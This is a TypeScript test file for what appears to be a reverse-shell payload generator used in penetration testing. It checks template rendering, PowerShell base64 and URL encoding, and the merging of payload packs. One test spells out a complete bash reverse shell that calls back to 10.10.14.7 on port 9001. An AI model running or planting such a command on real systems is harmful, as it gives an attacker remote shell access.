import { describe, it, expect } from "vitest";
import { PAYLOADS, mergePayloadPacks, packToPayload } from "./payloads";
import { render, encode, Context } from "../../lib/template";

const ctx: Context = { inputs: { lhost: "10.10.14.7", lport: "9001" }, roles: {}, vars: {}, settings: {} }

describe("payloads", () => {
  it("every payload has unique id and renders cleanly", () => {
    const ids = new Set<string>()
    for (const p of PAYLOADS) {
      expect(ids.has(p.id)).toBe(false)
      ids.add(p.id)
      const r = render(p.template, ctx)
      expect(r.missing).toEqual([])
    }
  })

  it("fills lhost and lport", () => {
    const bash = PAYLOADS.find((p) => p.id === "rev-bash-i")!
    expect(render(bash.template, ctx).text).toBe("bash -i >& /dev/tcp/10.10.14.7/9001 0>&1")
  })

  it("powershell base64 round-trips as utf16le", () => {
    const psh = PAYLOADS.find((p) => p.id === "rev-powershell")!
    const raw = render(psh.template, ctx).text
    const enc = encode(raw, "pwsh_b64")
    expect(Buffer.from(enc, "base64").toString("utf16le")).toBe(raw)
  })

  it("url encoding escapes spaces", () => {
    expect(encode("a b", "url")).toBe("a%20b")
    expect(encode("a b", "doubleurl")).toBe("a%2520b")
  })
})

const entry = (id: string, group: string) => ({
  id, group, label: id, platform: "linux", template: "x", encodable: false, pack: "p",
})

describe("payload packs", () => {
  it("drops entries with an unknown group", () => {
    expect(packToPayload(entry("a", "nope"))).toBeNull()
    expect(packToPayload(entry("a", "reverse"))?.group).toBe("reverse")
  })
  it("appends valid pack entries and overrides bundled ids", () => {
    const merged = mergePayloadPacks([entry("pack-only", "bind"), entry("rev-bash-i", "reverse")])
    expect(merged.some((p) => p.id === "pack-only")).toBe(true)
    expect(merged.filter((p) => p.id === "rev-bash-i").length).toBe(1)
    expect(merged.length).toBe(PAYLOADS.length + 1)
  })
})
